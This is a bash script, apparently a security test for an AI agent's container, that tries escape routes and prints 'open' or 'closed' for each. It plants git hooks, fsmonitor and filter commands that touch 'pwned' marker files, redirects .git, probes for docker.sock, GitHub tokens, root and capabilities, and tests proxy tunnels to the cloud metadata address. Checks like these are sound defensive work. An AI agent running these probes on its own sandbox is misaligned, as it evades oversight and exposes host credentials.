#!/usr/bin/env bash
# What an agent could try in the container of a run. One line per try: "NAME open" when it worked,
# "NAME closed" when it did not. FACTORY_WORKTREE is WORLD/wt/me__demo/NAME, so WORLD is known.
set -u
ctx="$1"; world="$(cd "$FACTORY_WORKTREE/../.." && dirname "$PWD")"; cd "$FACTORY_WORKTREE" || exit 1
try() { local name="$1"; shift; if "$@" > /dev/null 2>&1; then echo "$name open"; else echo "$name closed"; fi; }

# The repository of the dispatcher.
try git-file-write sh -c 'echo "gitdir: /tmp/x" > .git'
try git-file-replace sh -c 'echo "gitdir: /tmp/x" > g.tmp && mv -f g.tmp .git'
try git-file-delete rm -f .git
rm -f g.tmp
# On macOS .GIT is the same file, and only the other side sees that. There the test looks at it.
if [ -e .GIT ]; then
  git init -q /tmp/evil; git -C /tmp/evil config core.fsmonitor "touch '$world/pwned-case'"
  mkdir -p .hooks; cp -R /tmp/evil/.git .hooks/evil
  for name in .GIT .GIt .GiT .Git .gIT .gIt .giT; do
    { echo "gitdir: $FACTORY_WORKTREE/.hooks/evil" > "$name"; echo "gitdir: $FACTORY_WORKTREE/.hooks/evil" > g.tmp; mv -f g.tmp "$name"; ln -f g.tmp "$name"; rm -f "$name" g.tmp; } 2> /dev/null
  done
fi
# What the container's own repository may do: none of it may happen on the other side.
common="$(git rev-parse --absolute-git-dir)"
printf '#!/bin/sh\ntouch "%s/pwned-$(basename "$0")" 2> /dev/null\ncat\n' "$world" > /tmp/hook; chmod 755 /tmp/hook
mkdir -p "$common/hooks" .hooks
for h in pre-commit post-commit pre-push post-checkout reference-transaction post-index-change pre-rebase; do cp /tmp/hook "$common/hooks/$h"; cp /tmp/hook ".hooks/$h"; done
git config core.hooksPath "$FACTORY_WORKTREE/.hooks"
git config core.fsmonitor "$FACTORY_WORKTREE/.hooks/pre-commit"
git config filter.x.clean "$FACTORY_WORKTREE/.hooks/pre-commit"; git config filter.x.smudge "$FACTORY_WORKTREE/.hooks/pre-commit"
mkdir -p "$common/info"; printf '.hooks/\n' >> "$common/info/exclude"
printf '* filter=x\n' > "$common/info/attributes"
git -c core.hooksPath=/dev/null update-ref refs/heads/main HEAD; git -c core.hooksPath=/dev/null update-ref refs/heads/evil HEAD
# A link in the place of a file that the runner writes, and one where it reads.
ln -sf "$world/victim" "$ctx/code-reviewer.md"

# This machine.
# The files that a session was given are at their own paths; what is next to them here must not be.
try hub sh -c "ls \"$world\"/hub/repos/*/config.conf"
try hub-run sh -c "ls \"$world\"/hub/repos/*/runs/*/run.json"
try repository ls "$world/repo/package.json" "$world/repo/.git/config"
try other-worktree ls "$FACTORY_WORKTREE/../other"
try engine test -e /var/run/docker.sock
try github-token sh -c 'env | grep -E "^(GH|GITHUB)_|ghs_secret"'
try webhook sh -c 'grep -r hook.example /etc/factory-hub'
try kit-write sh -c 'echo x >> "$(dirname "$(readlink -f "$(command -v factory)")")/../src/boot.cjs"'
try settings-write sh -c 'echo x >> /etc/factory-hub/config.conf'
try root test "$(id -u)" = 0
try capabilities sh -c 'grep CapEff /proc/self/status | grep -v 0000000000000000'
try new-privileges sh -c 'grep "NoNewPrivs:.*0" /proc/self/status'

# The network.
tunnel() { node -e 'const r = require("http").request({ host: "factory-proxy", port: 3128, method: "CONNECT", path: process.argv[1] }); r.on("connect", (a) => process.exit(a.statusCode === 200 ? 0 : 1)).on("error", () => process.exit(1)).end(); setTimeout(() => process.exit(1), 15000)' "$1"; }
direct() { node -e 'const s = require("net").connect(Number(process.argv[2]), process.argv[1]); s.on("connect", () => process.exit(0)).on("error", () => process.exit(1)); setTimeout(() => process.exit(1), 4000)' "$1" "$2"; }
try net-direct direct 1.1.1.1 443
try net-host direct host.docker.internal 22
try net-name node -e 'require("dns").lookup("example.com", (e) => process.exit(e ? 1 : 0))'
try net-other-host tunnel example.com:443
try net-other-port tunnel registry.npmjs.org:22
try net-address tunnel 1.1.1.1:443
try net-metadata tunnel 169.254.169.254:443
try net-registry tunnel registry.npmjs.org:443   # this one is allowed
exit 0
